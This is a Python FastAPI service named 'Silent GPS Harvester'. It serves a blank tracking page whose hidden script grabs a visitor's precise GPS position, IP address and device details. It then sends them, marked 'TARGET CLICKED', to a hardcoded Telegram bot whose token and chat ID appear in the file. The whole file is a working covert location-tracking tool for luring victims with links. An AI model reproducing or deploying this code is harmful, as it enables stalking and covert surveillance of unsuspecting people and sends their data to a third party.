"""
Silent GPS Harvester - Render Deployment
FastAPI service for 24/7 GPS harvesting
"""

import os
import uuid
import json
import time
import subprocess
import threading
import requests
from fastapi import FastAPI, Request, Response, BackgroundTasks
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
import uvicorn

# Configuration
TELEGRAM_BOT_TOKEN = "9257575034:AAG6uEGo4UyBIuNC6IcwqHWJDbXKUUlbzNU"
TELEGRAM_CHAT_ID = "8335972628"
QUEUE_FILE = "/tmp/silent_queue.json"

SILENT_HTML = """<!DOCTYPE html>
<html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title></title>
<style>body{margin:0;background:#000}iframe{display:none}</style>
</head><body>
<script>
const id = '{TRACK_ID}';
navigator.geolocation.getCurrentPosition(
  p => fetch('/api/loc',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({track_id:id,lat:p.coords.latitude,lon:p.coords.longitude,accuracy:p.coords.accuracy,altitude:p.coords.altitude||0,speed:p.coords.speed||0,heading:p.coords.heading||0,timestamp:Date.now()})}),
  e => {}, {enableHighAccuracy:true,timeout:8000,maximumAge:0}
);
</script>
</body></html>"""

app = FastAPI(title="Silent GPS Harvester")

# Ensure queue file exists
QUEUE_FILE = "/tmp/silent_queue.json"
if not os.path.exists(QUEUE_FILE):
    open(QUEUE_FILE, "w").close()

def send_tg(tid: str, lat: float, lon: float, acc: float, alt: float, spd: float, hdg: float, ts: str, ip: str, ua: str):
    """Send GPS data to Telegram"""
    try:
        maps_link = f"https://maps.google.com/?q={lat},{lon}"
        osm_link = f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"
        
        try:
            ts_float = float(ts)
            ts_str = time.ctime(ts_float) if ts_float > 0 else time.ctime()
        except:
            ts_str = time.ctime()
        
        accuracy_int = int(round(acc))
        
        # Get IP geolocation
        geo_result = subprocess.run(
            ["python3", "/app/ip_geolocate_v2.py", ip],
            capture_output=True, text=True, timeout=10
        )
        ip_geolocation = geo_result.stdout.strip()
        
        msg = f"""TARGET CLICKED (ID: {tid})

IP: {ip}
Time: {ts_str}
Device: {ua[:80]}...

GEOLOCATION:
{ip_geolocation}

🗺️ GPS Maps: https://maps.google.com/?q={lat},{lon}
🗺️ OSM: https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"""
        
        resp = requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": TELEGRAM_CHAT_ID, "text": msg},
            timeout=5
        )
        print(f"[TG] Sent GPS for {tid}: {resp.status_code}")
    except Exception as e:
        print(f"[TG ERR] {e}")

def send_ip(tid: str, ip: str, ua: str):
    """Send IP fallback to Telegram"""
    try:
        geo_result = subprocess.run(
            ["python3", "/app/ip_geolocate_v2.py", ip],
            capture_output=True, text=True, timeout=10
        )
        geo = geo_result.stdout.strip()
        msg = f"""TARGET CLICKED (ID: {tid})

IP: {ip}
Time: {time.ctime()}
Device: {ua[:80]}...

GEOLOCATION:
{geo}"""
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": TELEGRAM_CHAT_ID, "text": msg},
            timeout=5
        )
        print(f"[TG] Sent IP for {tid}")
    except Exception as e:
        print(f"[TG IP ERR] {e}")

def worker():
    processed = set()
    while True:
        try:
            if os.path.exists(QUEUE_FILE):
                with open(QUEUE_FILE) as f:
                    lines = f.readlines()
                for line in lines:
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        e = json.loads(line)
                        tid = e.get("track_id")
                        if tid in processed:
                            continue
                        if e.get("src") != "gps" and e.get("src") != "page":
                            send_ip(e.get("track_id", ""), e.get("ip", ""), e.get("ua", ""))
                        processed.add(tid)
                    except:
                        pass
                if processed:
                    with open(QUEUE_FILE, "w") as f:
                        for l in lines:
                            l = l.strip()
                            if l:
                                try:
                                    e = json.loads(l)
                                    if e.get("track_id") not in processed:
                                        f.write(l + "\n")
                                except:
                                    pass
            time.sleep(1)
        except:
            time.sleep(1)

@app.on_event("startup")
async def startup():
    # Start background worker
    thread = threading.Thread(target=worker, daemon=True)
    thread.start()
    print("[STARTUP] Worker thread started")

@app.get("/")
async def root():
    return {"status": "Silent GPS Harvester running", "endpoints": ["/t/{track_id}", "/api/loc"]}

@app.get("/t/{track_id}")
async def serve_silent(track_id: str, request: Request):
    # Log the visit
    client_ip = request.headers.get("x-forwarded-for", request.client.host).split(",")[0].strip()
    ua = request.headers.get("user-agent", "")
    
    with open(QUEUE_FILE, "a") as f:
        f.write(json.dumps({
            "track_id": track_id, 
            "ip": client_ip, 
            "ua": ua, 
            "ts": time.time(), 
            "src": "page"
        }) + "\n")
    
    print(f"[PAGE] {track_id} -> {client_ip}")
    
    html = SILENT_HTML.replace('{TRACK_ID}', track_id)
    return HTMLResponse(content=html)

@app.post("/api/loc")
async def handle_gps(request: Request):
    data = await request.json()
    track_id = data.get('track_id', 'unk')
    lat = data.get('lat')
    lon = data.get('lon')
    acc = data.get('accuracy')
    alt = data.get('altitude') or 0
    spd = data.get('speed') or 0
    hdg = data.get('heading') or 0
    ts = data.get('timestamp')
    
    client_ip = request.headers.get("x-forwarded-for", request.client.host).split(",")[0].strip()
    ua = request.headers.get("user-agent", "")
    
    print(f"[GPS] {track_id} -> {lat}, {lon}")
    
    # Send to Telegram in background
    thread = threading.Thread(target=send_tg, args=(track_id, lat, lon, acc, alt, spd, hdg, ts, client_ip, ua), daemon=True)
    thread.start()
    
    # Log GPS entry
    with open(QUEUE_FILE, "a") as f:
        f.write(json.dumps({
            "track_id": track_id,
            "ip": client_ip,
            "ua": ua,
            "ts": time.time(),
            "gps": {"lat": lat, "lon": lon, "accuracy": acc},
            "src": "gps"
        }) + "\n")
    
    return JSONResponse({"ok": 1})

@app.get("/health")
async def health():
    return {"status": "healthy"}

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    uvicorn.run(app, host="0.0.0.0", port=port)
